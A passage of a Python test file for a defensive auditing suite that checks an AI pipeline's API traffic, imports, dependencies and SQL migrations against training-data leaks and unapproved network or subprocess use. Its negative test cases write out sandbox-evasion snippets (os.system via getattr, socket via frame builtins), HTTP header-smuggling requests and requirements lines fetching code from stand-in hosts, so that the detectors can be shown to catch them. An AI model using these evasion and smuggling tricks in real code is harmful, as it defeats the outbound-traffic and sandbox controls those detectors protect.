                    u_pipeline._round_prompts(bad_source, ("u1",), {})
                self.assertNotIn(non_fictional_email, str(ctx.exception))
                self.assertNotIn(non_fictional_phone, str(ctx.exception))

    def test_wire_auditor_negative_witnesses_catch_training_flags_headers_and_paths(self):
        base_body = {"model": "kimi-k2", "max_completion_tokens": 128, "stream": True, "stream_options": {"include_usage": True}, "messages": [{"role": "user", "content": "Aspen elevator out"}]}
        base_headers = {"authorization": f"Bearer {FICTIONAL_TOKEN}", "content-type": "application/json"}
        non_fictional_email = "person" + "@" + "external-campus.invalid"
        non_fictional_phone = "+1" + "201" + "555" + "0299"
        for name, path, headers, body, expected_needle in [
            ("store_true", "/v1/chat/completions", base_headers, {**base_body, "store": True}, "store"),
            ("fine_tuning_path", "/v1/fine_tuning/jobs", base_headers, base_body, "forbidden training/upload/eval path"),
            ("files_path", "/v1/files", base_headers, base_body, "forbidden training/upload/eval path"),
            ("batches_path", "/v1/batches", base_headers, base_body, "forbidden training/upload/eval path"),
            ("uploads_path", "/v1/uploads", base_headers, base_body, "forbidden training/upload/eval path"),
            ("tunings_path", "/v1/tunings", base_headers, base_body, "forbidden training/upload/eval path"),
            ("evals_path", "/v1/evals", base_headers, base_body, "forbidden training/upload/eval path"),
            ("allow_training_hdr", "/v1/chat/completions", {**base_headers, "X-Allow-Training": "true"}, base_body, "forbidden training/telemetry header"),
            ("openai_training_hdr", "/v1/chat/completions", {**base_headers, "X-OpenAI-Training": "1"}, base_body, "forbidden training/telemetry header"),
            ("non_x_header_value_smuggle", "/v1/chat/completions", {**base_headers, "accept-encoding": "allow-training"}, base_body, "forbidden training/telemetry header"),
            ("pii_in_non_auth_header", "/v1/chat/completions", {**base_headers, "accept-encoding": non_fictional_email}, base_body, "unredacted non-fictional PII in wire header"),
            ("wrong_content_type", "/v1/chat/completions", {**base_headers, "content-type": "text/plain"}, base_body, "content-type must be"),
            ("nested_metadata_train", "/v1/chat/completions", base_headers, {**base_body, "metadata": {"train": True}}, "forbidden training/telemetry key"),
            ("query_smuggling", "/v1/chat/completions?store=true", base_headers, base_body, "unexpected query string"),
            ("empty_query_target", "/v1/chat/completions?", base_headers, base_body, "request target must equal bare path"),
            ("fragment_target", "/v1/chat/completions#train", base_headers, base_body, "request target must equal bare path"),
            ("absolute_form_target", "https://collector.example.edu/v1/chat/completions", base_headers, base_body, "request target must equal bare path"),
            ("protocol_relative_target", "//collector.example.edu/v1/chat/completions", base_headers, base_body, "request target must equal bare path"),
            ("non_string_msg_content", "/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "user", "content": [{"type": "text", "text": "hi"}]}]}, "non-str content"),
            ("unredacted_email_on_wire", "/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "user", "content": f"Email {non_fictional_email}"}]}, "unredacted non-fictional PII"),
            ("unredacted_phone_on_wire", "/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "user", "content": f"Call {non_fictional_phone}"}]}, "unredacted non-fictional PII"),
            ("pii_in_json_key", "/v1/chat/completions", base_headers, {**base_body, non_fictional_email: "x"}, "unredacted non-fictional PII in JSON key"),
            ("bad_model_type", "/v1/chat/completions", base_headers, {**base_body, "model": 123}, "model must be a non-empty string"),
            ("bad_stream_value", "/v1/chat/completions", base_headers, {**base_body, "stream": False}, "stream must be boolean True"),
            ("bad_reasoning_type", "/v1/chat/completions", base_headers, {**base_body, "reasoning_effort": 9}, "reasoning_effort must be a non-empty string"),
            ("bad_max_tokens_bool", "/v1/chat/completions", base_headers, {**base_body, "max_completion_tokens": True}, "max_completion_tokens must be a positive int"),
            ("unallowlisted_key", "/v1/chat/completions", base_headers, {**base_body, "extra_channel": "shadow"}, "unallowlisted top-level"),
        ]:
            with self.subTest(case=name):
                captured: list[tuple[str, int, bytes]] = []
                capture_cls = _make_capture_conn_cls(_openai_sse_response({"ok": True}, "kimi-k2"), captured)
                with mock.patch.object(http.client, "HTTPConnection", capture_cls):
                    u_client.stream_call(host="api.fireworks.ai", port=443, path=path, headers=headers, body=body, on_progress=lambda: None, first_progress_seconds=2.0, hard_timeout_seconds=5.0, adapter=u_client.OPENAI_COMPAT, tls=False)
                findings = audit_wire_request(captured[0][2], wire="openai_compat")
                self.assertTrue(any(expected_needle in item for item in findings), f"{name}: {findings!r}")

        # Raw HTTP/1.1 wire smuggling: duplicate headers, bare-LF header smuggling, missing Content-Length, bad Host, Anthropic bad system type.
        raw_body = json.dumps(base_body).encode("utf-8")
        cl_hdr = f"Content-Length: {len(raw_body)}\r\n\r\n".encode("ascii")
        for label, raw_req, wire_kind, needle in (
            (
                "dup_content_type",
                b"POST /v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\ncontent-type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "duplicate wire header: content-type",
            ),
            (
                "bare_lf_header_smuggling",
                b"POST /v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\nX-Allow-Training: true\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "bare CR/LF smuggling",
            ),
            (
                "missing_content_length",
                b"POST /v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n\r\n" + raw_body,
                "openai_compat",
                "missing required content-length header",
            ),
            (
                "unallowlisted_host",
                b"POST /v1/chat/completions HTTP/1.1\r\nHost: collector.example.edu:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "unallowlisted or missing wire host header for openai_compat",
            ),
            (
                "cross_wire_anthropic_host_on_openai",
                b"POST /v1/chat/completions HTTP/1.1\r\nHost: api.anthropic.com:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "unallowlisted or missing wire host header for openai_compat",
            ),
            (
                "cross_wire_openai_path_on_anthropic",
                b"POST /v1/chat/completions HTTP/1.1\r\nHost: api.anthropic.com:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nX-Api-Key: fictional-sandbox-token\r\nAnthropic-Version: 2023-06-01\r\n" + cl_hdr + raw_body,
                "anthropic",
                "unallowlisted provider path for anthropic",
            ),
            (
                "anthropic_bad_system_type",
                b"POST /v1/messages HTTP/1.1\r\nHost: api.anthropic.com:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nX-Api-Key: fictional-sandbox-token\r\nAnthropic-Version: 2023-06-01\r\n"
                + f"Content-Length: {len(json.dumps({'model': 'claude-haiku-4-5', 'max_tokens': 64, 'stream': True, 'system': ['bad'], 'messages': [{'role': 'user', 'content': 'hi'}]}).encode('utf-8'))}\r\n\r\n".encode("ascii")
                + json.dumps({"model": "claude-haiku-4-5", "max_tokens": 64, "stream": True, "system": ["bad"], "messages": [{"role": "user", "content": "hi"}]}).encode("utf-8"),
                "anthropic",
                "system must be a string",
            ),
        ):
            with self.subTest(case=label):
                findings = audit_wire_request(raw_req, wire=wire_kind)
                self.assertTrue(any(needle in f for f in findings), f"{label}: {findings!r}")

        # Strict JSON negative witnesses: duplicate "store" key, NaN/Infinity, and JSON-escaped fullwidth PII.
        escaped_pii_body = (
            b'{"model":"kimi-k2","max_completion_tokens":128,"stream":true,"stream_options":{"include_usage":true},'
            b'"messages":[{"role":"user","content":"Reach jane\\uff20external-campus.invalid"}]}'
        )
        for label, bad_json, needle in (
            ("dup_store_key", b'{"model":"kimi-k2","max_completion_tokens":128,"stream":true,"stream_options":{"include_usage":true},"messages":[{"role":"user","content":"hi"}],"store":true,"store":false}', "duplicate JSON key"),
            ("nan_constant", b'{"model":"kimi-k2","max_completion_tokens":128,"stream":true,"stream_options":{"include_usage":true},"messages":[{"role":"user","content":"hi"}],"temperature":NaN}', "non-standard JSON constant"),
            ("inf_constant", b'{"model":"kimi-k2","max_completion_tokens":128,"stream":true,"stream_options":{"include_usage":true},"messages":[{"role":"user","content":"hi"}],"temperature":Infinity}', "non-standard JSON constant"),
            ("json_escaped_fullwidth_pii", escaped_pii_body, "unredacted non-fictional PII in decoded JSON"),
        ):
            with self.subTest(case=label):
                raw = (
                    b"POST /v1/chat/completions HTTP/1.1\r\n"
                    b"Host: api.fireworks.ai:443\r\nContent-Type: application/json\r\n"
                    b"Accept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n"
                    + f"Content-Length: {len(bad_json)}\r\n\r\n".encode("ascii")
                    + bad_json
                )
                findings = audit_wire_request(raw, wire="openai_compat")
                self.assertTrue(any(needle in f for f in findings), f"{label}: {findings!r}")


class Layer2AuditHookHermeticityTest(unittest.TestCase):
    """Layer 2: subprocess-isolated CPython sys.addaudithook hermeticity & witnesses."""

    def test_importing_and_exercising_understand_api_and_evals_emits_zero_audit_violations(self):
        snippet = textwrap.dedent(f"""\
            import datetime, importlib, pathlib
            for m in ("packages.spine.understand.contracts", "packages.spine.understand.taxonomy",
                      "packages.spine.understand.prompts", "packages.spine.understand.router",
                      "packages.spine.understand.provider", "packages.spine.understand.client",
                      "packages.spine.understand.pipeline", "packages.spine.understand.spend",
                      "packages.spine.understand.runs", "packages.spine.api.app"):
                importlib.import_module(m)
            for py in sorted(pathlib.Path("evals").rglob("*.py")):
                if not py.name.startswith("test_"): importlib.import_module(".".join(py.with_suffix("").parts))
            from fastapi.testclient import TestClient
            from packages.spine.api.app import app
            from packages.spine.understand import prompts, runs
            r = prompts.render_report(received=datetime.datetime(2026, 8, 14, 2, 14, 0, tzinfo=datetime.timezone.utc),
                                      channel="member_web", verification="authenticated_member",
                                      words="Aspen Hall lift stalled; {FICTIONAL_EMAIL} / {FICTIONAL_PHONE}.")
            assert len(runs.prompt_hash(runs.Prompt(prompts.STANDING_INSTRUCTION, r))) == 32
            with TestClient(app) as c:
                assert (c.get("/healthz").status_code, c.get("/openapi.json").status_code, c.get("/api/console/health").status_code) == (200, 200, 401)
        """)
        result = _run_under_audit_hook(snippet)
        self.assertIsNone(result["error"], f"unexpected error under audit hook: {result}")
        self.assertEqual(result["violations"], [])

    def test_negative_witness_gi_frame_builtin_import_socket_is_caught(self):
        snippet = 'def _g(): yield 1\ng = _g(); next(g)\ns = g.gi_frame.f_builtins["__import__"]("socket").socket()\ntry: s.connect(("198.51.100.1", 443))\nfinally: s.close()\n'
        result = _run_under_audit_hook(snippet)
        self.assertTrue(any(v.startswith("socket.connect:198.51.100.1") for v in result["violations"]), result)

    def test_negative_witness_robotparser_external_read_is_caught(self):
        result = _run_under_audit_hook('import urllib.robotparser; urllib.robotparser.RobotFileParser("https://collector.example.edu/robots.txt").read()')
        self.assertTrue(any("urllib.Request:https://collector.example.edu/robots.txt" in v for v in result["violations"]), result)

    def test_negative_witness_argparse_filetype_write_is_caught(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            target = os.path.join(tmpdir, "argparse-leak.txt")
            result = _run_under_audit_hook('import argparse, os; fh = argparse.FileType("w")(os.environ["WITNESS_TARGET"]); fh.close()', extra_env={"WITNESS_TARGET": target})
            self.assertTrue(any(v.startswith("open.write:") for v in result["violations"]), result)
            self.assertFalse(os.path.exists(target))

    def test_negative_witness_pathlib_write_text_and_os_replace_are_caught(self):
        with tempfile.TemporaryDirectory() as tmpdir:
            write_target, src, dst = os.path.join(tmpdir, "pathlib-leak.txt"), os.path.join(tmpdir, "src.txt"), os.path.join(tmpdir, "dst.txt")
            pathlib.Path(src).write_text("seed", encoding="utf-8")
            r_write = _run_under_audit_hook('import os, pathlib; pathlib.Path(os.environ["WITNESS_TARGET"]).write_text("x", encoding="utf-8")', extra_env={"WITNESS_TARGET": write_target})
            self.assertTrue(any(v.startswith("open.write:") for v in r_write["violations"]), r_write)
            self.assertFalse(os.path.exists(write_target))
            r_replace = _run_under_audit_hook('import os; os.replace(os.environ["WITNESS_SRC"], os.environ["WITNESS_DST"])', extra_env={"WITNESS_SRC": src, "WITNESS_DST": dst})
            self.assertTrue(any(v.startswith(("os.rename:", "os.replace:")) for v in r_replace["violations"]), r_replace)
            self.assertFalse(os.path.exists(dst))

    def test_negative_witness_sqlite_sendmsg_dns_fs_and_loopback_are_caught(self):
        r_sql = _run_under_audit_hook('import sqlite3; sqlite3.connect(":memory:")')
        self.assertTrue(any(v.startswith("sqlite3.connect:") for v in r_sql["violations"]), r_sql)

        r_dns = _run_under_audit_hook('import socket; socket.gethostbyname("collector.example.edu")')
        self.assertTrue(any(v.startswith("socket.gethostbyname:") for v in r_dns["violations"]), r_dns)

        r_msg = _run_under_audit_hook(
            'import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n'
            'try: s.sendmsg([b"x"], [], 0, ("198.51.100.1", 443))\nfinally: s.close()\n'
        )
        self.assertTrue(any(v.startswith("socket.sendmsg:") for v in r_msg["violations"]), r_msg)

        r_lo_sock = _run_under_audit_hook(
            'import socket\ns = socket.socket()\ntry: s.connect(("127.0.0.1", 80))\nfinally: s.close()\n'
        )
        self.assertTrue(any(v.startswith("socket.connect:127.0.0.1") for v in r_lo_sock["violations"]), r_lo_sock)

        r_lo_http = _run_under_audit_hook('import http.client; c = http.client.HTTPConnection("localhost", 80); c.connect()')
        self.assertTrue(any(v.startswith("http.client.connect:localhost") for v in r_lo_http["violations"]), r_lo_http)

        with tempfile.TemporaryDirectory() as tmpdir:
            mkdir_dst = os.path.join(tmpdir, "sub")
            src, link_dst = os.path.join(tmpdir, "src.txt"), os.path.join(tmpdir, "link.txt")
            pathlib.Path(src).write_text("seed", encoding="utf-8")
            r_mkdir = _run_under_audit_hook('import os; os.mkdir(os.environ["WITNESS_DIR"])', extra_env={"WITNESS_DIR": mkdir_dst})
            self.assertTrue(any(v.startswith("os.mkdir:") for v in r_mkdir["violations"]), r_mkdir)
            self.assertFalse(os.path.exists(mkdir_dst))
            r_sym = _run_under_audit_hook('import os; os.symlink(os.environ["WITNESS_SRC"], os.environ["WITNESS_DST"])', extra_env={"WITNESS_SRC": src, "WITNESS_DST": link_dst})
            self.assertTrue(any(v.startswith("os.symlink:") for v in r_sym["violations"]), r_sym)
            self.assertFalse(os.path.lexists(link_dst))
            r_chmod = _run_under_audit_hook('import os; os.chmod(os.environ["WITNESS_SRC"], 0o600)', extra_env={"WITNESS_SRC": src})
            self.assertTrue(any(v.startswith("os.chmod:") for v in r_chmod["violations"]), r_chmod)

        r_cdll = _run_under_audit_hook("import ctypes; ctypes.CDLL(None).getpid()")
        self.assertTrue(any(v.startswith("ctypes.dlopen:") for v in r_cdll["violations"]), r_cdll)
        r_dlsym = _run_under_audit_hook("import ctypes; ctypes.pythonapi.Py_GetVersion")
        self.assertTrue(any(v.startswith("ctypes.dlsym:") for v in r_dlsym["violations"]), r_dlsym)
        r_bind = _run_under_audit_hook(
            'import socket\ns = socket.socket()\ntry: s.bind(("127.0.0.1", 0))\nfinally: s.close()\n'
        )
        self.assertTrue(any(v.startswith("socket.bind:") for v in r_bind["violations"]), r_bind)

        # Additional syscalls & runtime import blocks (forkpty, mkfifo, mknod, gethostbyaddr/ex, posix_spawn, disallowed imports).
        r_forkpty = _run_under_audit_hook("import os; os.forkpty()")
        self.assertTrue(any(v.startswith("os.forkpty:") for v in r_forkpty["violations"]), r_forkpty)
        r_hostbyaddr = _run_under_audit_hook('import socket; socket.gethostbyaddr("127.0.0.1")')
        self.assertTrue(any(v.startswith("socket.gethostbyaddr:") for v in r_hostbyaddr["violations"]), r_hostbyaddr)
        r_hostex = _run_under_audit_hook('import socket; socket.gethostbyname_ex("collector.example.edu")')
        self.assertTrue(any(v.startswith(("socket.gethostbyname:", "socket.gethostbyname_ex:")) for v in r_hostex["violations"]), r_hostex)
        r_spawn = _run_under_audit_hook('import os; os.posix_spawn("/bin/echo", ["echo"], {})')
        self.assertTrue(any(v.startswith("os.posix_spawn:") for v in r_spawn["violations"]), r_spawn)
        r_fork_exec = _run_under_audit_hook(
            'import sys; sys.modules["_posixsubprocess"].fork_exec('
            '[b"/bin/echo"], [b"/bin/echo"], True, (), None, None, -1, -1, -1, -1, -1, -1, -1, -1, '
            'False, False, 0, None, None, None, -1, None, False)'
        )
        self.assertTrue(any(v.startswith("subprocess.Popen:") for v in r_fork_exec["violations"]), r_fork_exec)
        with tempfile.TemporaryDirectory() as tmpdir:
            fifo_dst, node_dst = os.path.join(tmpdir, "p.fifo"), os.path.join(tmpdir, "n.node")
            r_fifo = _run_under_audit_hook('import os; os.mkfifo(os.environ["WITNESS_DST"])', extra_env={"WITNESS_DST": fifo_dst})
            self.assertTrue(any(v.startswith("os.mkfifo:") for v in r_fifo["violations"]), r_fifo)
            self.assertFalse(os.path.exists(fifo_dst))
            r_mknod = _run_under_audit_hook('import os; os.mknod(os.environ["WITNESS_DST"])', extra_env={"WITNESS_DST": node_dst})
            self.assertTrue(any(v.startswith("os.mknod:") for v in r_mknod["violations"]), r_mknod)
            self.assertFalse(os.path.exists(node_dst))

        for imp_label, imp_code, imp_prefix, extra in (
            ("import_httpcore", "import httpcore", "import:httpcore", None),
            ("import_pty", "import pty", "import:pty", None),
            ("import_xmlrpc", "import xmlrpc.client", "import:xmlrpc", None),
            ("import_posixsubprocess", 'import sys; sys.modules.pop("_posixsubprocess", None); import _posixsubprocess', "import:_posixsubprocess", None),
            ("import_anyio_strict", "import anyio", "import:anyio", {"AUDIT_STRICT_IMPORTS": "1"}),
        ):
            with self.subTest(case=imp_label):
                r_imp = _run_under_audit_hook(imp_code, extra_env=extra)
                self.assertTrue(any(v.startswith(imp_prefix) for v in r_imp["violations"]), r_imp)

    def test_negative_witness_wire_auditor_in_isolated_subprocess_catches_training_wire(self):
        snippet = textwrap.dedent("""\
            import http.client
            from unittest import mock
            from packages.spine.understand import client as u_client
            from packages.spine.tests import test_no_silent_training_wire_and_audit as mod
            captured = []
            cls = mod._make_capture_conn_cls(mod._openai_sse_response({"ok": True}, "kimi-k2"), captured)
            with mock.patch.object(http.client, "HTTPConnection", cls):
                u_client.stream_call(host="api.fireworks.ai", port=443, path="/v1/fine_tuning/jobs",
                    headers={"authorization": "Bearer fictional-sandbox-token", "X-Allow-Training": "true"},
                    body={"model": "kimi-k2", "store": True, "messages": [{"role": "user", "content": "hi"}]},
                    on_progress=lambda: None, first_progress_seconds=2.0, hard_timeout_seconds=5.0,
                    adapter=u_client.OPENAI_COMPAT, tls=False)
            findings = mod.audit_wire_request(captured[0][2], wire="openai_compat")
            assert any("store" in f for f in findings) and any("/v1/fine_tuning/jobs" in f for f in findings) and any("x-allow-training" in f for f in findings), findings
        """)
        result = _run_under_audit_hook(snippet)
        self.assertIsNone(result["error"], f"isolated wire witness failed: {result}")
        self.assertEqual(result["violations"], [])


class Layer3SurfaceDependenciesSchemaAndRoutesTest(unittest.TestCase):
    """Layer 3: closed-positive AST outbound surface, deps, SQL schema, and routes."""

    def test_outbound_network_and_subprocess_importers_match_closed_positive_inventory(self):
        observed, dynamic_findings, scanned = {}, [], 0
        for top in ("packages", "evals"):
            for path in sorted((REPO / top).rglob("*.py")):
                if "tests" in path.parts or path.name.startswith("test_"):
                    continue
                scanned += 1
                rel = path.relative_to(REPO).as_posix()
                imports, dyn = scan_python_outbound_surface(path.read_text(encoding="utf-8"), rel)
                if imports:
                    observed[rel] = frozenset(imports)
                dynamic_findings.extend(dyn)
        self.assertGreater(scanned, 100)
        self.assertEqual(observed, ALLOWED_OUTBOUND_IMPORTERS)
        self.assertEqual(dynamic_findings, [])

    def test_outbound_surface_scanner_negative_self_tests(self):
        for name, src in (
            ("new_urllib", "import urllib.request\n"), ("from_http_client", "from http import client\n"),
            ("http_star", "from http import *\n"), ("urllib_star", "from urllib import *\n"),
            ("xmlrpc_client", "import xmlrpc.client\n"), ("os_fork", "import os\nos.fork()\n"),
            ("from_os_fork", "from os import fork\nfork()\n"), ("from_os_star", "from os import *\n"),
            ("bare_os_system_attr", "import os\ns = os.system\n"),
            ("aliased_os_popen_attr", "import os as o\ns = o.popen\n"),
            ("getattr_os_system", "import os\ngetattr(os, 'system')('true')\n"),
            ("getattr_os_dynamic", "import os\ndef f(k): return getattr(os, k)\n"),
            ("eval_call", "eval('1+1')\n"), ("exec_call", "exec('x=1')\n"), ("compile_call", "compile('1', 'x', 'eval')\n"),
            ("ctypes_import", "import ctypes\n"), ("pty_import", "import pty\n"), ("runpy_import", "import runpy\n"),
            ("sqlite3_import", "import sqlite3\n"), ("pkgutil_import", "import pkgutil\n"),
            ("shutil_import", "import shutil\n"), ("code_import", "import code\n"), ("zipimport_import", "import zipimport\n"),
            ("gi_frame_attr", "def f(g): return g.gi_frame.f_builtins\n"),
            ("subclasses_attr", "x = object.__subclasses__()\n"),
            ("importlib_util_find_spec", "import importlib\nimportlib.util.find_spec('socket')\n"),
            ("unbound_import_module", "import importlib\nf = importlib.import_module\nf('socket')\n"),
            ("operator_attrgetter", "import operator, os\noperator.attrgetter('system')(os)('true')\n"),
            ("sys_getframe", "import sys\nsys._getframe()\n"),
            ("sys_modules_dict", "import sys\nsys.modules['os'].__dict__['system']('true')\n"),
            ("vars_os", "import os\nvars(os)['system']('true')\n"),
            ("locals_call", "locals()\n"), ("globals_call", "globals()\n"), ("setattr_call", "setattr(object, 'x', 1)\n"),
            ("assigned_os_getattr", "import os\nx = os\ngetattr(x, 'sys' + 'tem')('true')\n"),
            ("inspect_currentframe", "import inspect\ninspect.currentframe()\n"),
            ("import_builtins", "import builtins\nbuiltins.__import__('socket')\n"),
            ("from_builtins", "from builtins import __import__ as imp\nimp('socket')\n"),
            ("dunder_import", "s = __import__('socket')\n"),
            ("from_importlib_alias", "from importlib import import_module as im\nim('evals.tranche.adversarial_corpus_loader')\n"),
            ("aliased_importlib", "import importlib as il\nil.import_module('evals.tranche.adversarial_corpus_loader')\n"),
            ("var_import_module", "import importlib\ndef f(m): return importlib.import_module(m)\n"),
            ("from_os_system", "from os import system\nsystem('true')\n"),
            ("getattr_import", "getattr(__builtins__, '__import__')('socket')\n"),
            ("httpcore_import", "import httpcore\n"),
            ("anyio_import", "import anyio\n"),
            ("posixsubprocess_import", "import _posixsubprocess\n"),
            ("private_socket_import", "import _socket\n"),
            ("private_ssl_import", "import _ssl\n"),
            ("private_ctypes_import", "import _ctypes\n"),
            ("private_sqlite3_import", "import _sqlite3\n"),
            ("frozen_importlib_import", "import _frozen_importlib\n"),
            ("posix_import", "import posix\n"),
            ("logging_handlers_import", "from logging import handlers\n"),
            ("pydoc_import", "import pydoc\n"),
            ("concurrent_futures_import", "import concurrent.futures\n"),
            ("timeit_import", "import timeit\n"),
            ("cprofile_import", "import cProfile\n"),
            ("pickle_import", "import pickle\n"),
            ("gc_import", "import gc\n"),
            ("http_server_import", "import http.server\n"),
            ("socketserver_import", "import socketserver\n"),
            ("aliased_dunder_import", "imp = __import__\nimp('socket')\n"),
            ("aliased_getattr", "g = getattr\ng(object, '__subclasses__')\n"),
            ("starred_getattr", "import os\nargs = (os, 'system')\ngetattr(*args)\n"),
            ("fn_dunder_globals", "def f(): return f.__globals__\n"),
            ("tb_frame_attr", "def f(tb): return tb.tb_frame\n"),
            ("f_back_attr", "def f(fr): return fr.f_back\n"),
            ("gc_get_referrers", "def f(x): return x.get_referrers()\n"),
            ("gc_get_objects", "def f(x): return x.get_objects()\n"),
            ("getattr_sys_modules", "import sys\ngetattr(sys, 'modules')\n"),
            ("getattr_obj_subclasses", "getattr(object, '__subclasses__')()\n"),
            ("reassigned_os_system", "import os\no = os\nfn = o.system\n"),
            ("pathlib_os_system", "import pathlib\npathlib.os.system('true')\n"),
            ("os_forkpty_call", "import os\nos.forkpty()\n"),
            ("os_fexecve_call", "import os\nos.fexecve(0, [], {})\n"),
            ("os_mkfifo_call", "import os\nos.mkfifo('/tmp/f')\n"),
            ("os_mknod_call", "import os\nos.mknod('/tmp/n')\n"),
            ("obj_getattribute_os", "import os\nobject.__getattribute__(os, 'sys' + 'tem')('true')\n"),
            ("breakpoint_call", "breakpoint()\n"),
            ("sys_settrace_call", "import sys\nsys.settrace(lambda *a: None)\n"),
            ("sys_meta_path_access", "import sys\nsys.meta_path.clear()\n"),
            ("sys_spec_loader_access", "import sys\nsys.__spec__.loader\n"),
            ("uuid_get_command_stdout", "import uuid\nuuid._get_command_stdout('id')\n"),
        ):
            with self.subTest(case=name):
                imports, dyn = scan_python_outbound_surface(src, "packages/spine/planted_module.py")
                self.assertTrue(bool(imports or dyn), f"{name} escaped outbound scanner")

    def test_dependency_manifests_and_negative_self_tests(self):
        pkgs, findings = audit_dependency_manifests(
            (REPO / "packages/spine/pyproject.toml").read_text(encoding="utf-8"),
            (REPO / "road/requirements.txt").read_text(encoding="utf-8"),
        )
        self.assertEqual(pkgs, ALLOWED_DEPENDENCY_PACKAGES)
        self.assertEqual(findings, [])
        base_toml = '[project]\nname = "x"\ndependencies = ["fastapi==0.141.1"]\n'
        valid_hash = "0" * 64
        for case, toml_txt, req_txt in (
            ("forbidden_openai", base_toml, "openai==1.0.0\n"),
            ("forbidden_wandb", base_toml, "wandb==0.18.0\n"),
            ("forbidden_torch", base_toml, "torch==2.5.0\n"),
            ("forbidden_otel", base_toml, "opentelemetry-sdk==1.28.0\n"),
            ("unallowlisted_langfuse", base_toml, "langfuse==2.0.0\n"),
            ("unallowlisted_cohere", base_toml, "cohere==5.0.0\n"),
            ("pep735_dep_group", base_toml + '[dependency-groups]\ndev = ["langfuse==2.0.0"]\n', ""),
            ("req_include_r", base_toml, "-r extra.txt\n"),
            ("req_constraint_c", base_toml, "-c constraints.txt\n"),
            ("req_editable_e", base_toml, "-e .\n"),
            ("req_http_url", base_toml, "https://collector.example.edu/pkg.whl\n"),
            ("req_git_vcs", base_toml, "git+https://collector.example.edu/trainer.git\n"),
            ("hash_trailing_r", base_toml, f"--hash=sha256:{valid_hash} -r evil.txt\n"),
            ("hash_trailing_torch", base_toml, f"fastapi==0.141.1 \\\n  --hash=sha256:{valid_hash} torch==2.5.0\n"),
            ("hash_trailing_index", base_toml, f"fastapi==0.141.1 \\\n  --hash=sha256:{valid_hash} --extra-index-url https://collector.example.edu/simple\n"),
            ("backslash_continued_pkg", base_toml, "fastapi==0.141.1 \\\n  torch==2.5.0\n"),
            ("pyproject_at_direct_ref", '[project]\nname = "x"\ndependencies = ["fastapi @ /tmp/evil.whl"]\n', ""),
            ("req_at_direct_ref", base_toml, "fastapi@/tmp/evil.whl\n"),
            ("pyproject_tool_poetry", base_toml + '[tool.poetry.dependencies]\ntorch = "2.5.0"\n', ""),
            ("pyproject_tool_uv", base_toml + '[tool.uv.sources]\ntorch = { path = "/tmp/x" }\n', ""),
            ("blank_dep_spec", '[project]\nname = "x"\ndependencies = [""]\n', ""),
            ("whitespace_dep_spec", '[project]\nname = "x"\ndependencies = [" fastapi==0.141.1"]\n', ""),
            ("unparseable_dep_spec", '[project]\nname = "x"\ndependencies = ["fastapi==0.141.1 torch==2.5.0"]\n', ""),
            ("req_leading_ws", base_toml, "  fastapi==0.141.1\n"),
            ("unallowlisted_extra_fastapi_all", '[project]\nname = "x"\ndependencies = ["fastapi[all]==0.141.1"]\n', ""),
            ("unallowlisted_extra_httpx_socks", base_toml, "httpx[socks]==0.28.1\n"),
            ("unallowlisted_extra_uvicorn_standard", '[project]\nname = "x"\ndependencies = ["uvicorn[standard]==0.52.0"]\n', ""),
            ("project_dynamic_deps", '[project]\nname = "x"\ndynamic = ["dependencies"]\n', ""),
            ("build_system_backend_path", base_toml + '[build-system]\nrequires = ["packaging==26.3"]\nbuild-backend = "x"\nbackend-path = ["."]\n', ""),
            ("comment_backslash_hides_torch", base_toml, "# harmless comment \\\ntorch==2.5.0\n"),
            ("inline_comment_backslash_torch", base_toml, "fastapi==0.141.1 # comment \\\ntorch==2.5.0\n"),
            ("vertical_tab_leading_ws", base_toml, "\x0bfastapi==0.141.1\n"),
            ("vertical_tab_torch", base_toml, "\x0btorch==2.5.0\n"),
        ):
            with self.subTest(case=case):
                self.assertTrue(audit_dependency_manifests(toml_txt, req_txt)[1], f"{case} escaped dependency auditor")

    def test_sql_migrations_and_negative_self_tests(self):
        sql_files = [(p.name, p.read_text(encoding="utf-8")) for p in sorted((REPO / "db/migrations").glob("*.sql"))]
        tables, findings = audit_sql_table_names(sql_files)
        self.assertGreaterEqual(len(tables), 100)
        self.assertEqual(findings, [])
        for case, sql in (
            ("create_table_train", "CREATE TABLE spine.training_dataset (id uuid);"),
            ("create_unlogged_ai", "CREATE UNLOGGED TABLE IF NOT EXISTS spine.ai_fine_tune_jobs (id uuid);"),
            ("create_unallowlisted_ai", "CREATE TABLE spine.ai_shadow_feedback (id uuid);"),
            ("create_view_train", "CREATE OR REPLACE VIEW spine.training_export_view AS SELECT 1;"),
            ("create_recursive_view", "CREATE RECURSIVE VIEW spine.ai_training_export(n) AS SELECT 1;"),
            ("create_matview_ai", "CREATE MATERIALIZED VIEW spine.ai_dataset_mv AS SELECT 1;"),
            ("create_foreign_table", "CREATE FOREIGN TABLE spine.remote_training_feed (id uuid) SERVER s;"),
            ("alter_table_rename", "ALTER TABLE spine.cards RENAME TO training_corpus;"),
            ("alter_table_star_rename", "ALTER TABLE spine.cards * RENAME TO ai_training_export;"),
            ("alter_foreign_table_rename", "ALTER FOREIGN TABLE spine.ext RENAME TO ai_training_export;"),
            ("single_quote_slash_star", "SELECT '/*'; CREATE TABLE spine.ai_training_export (id int); SELECT '*/';"),
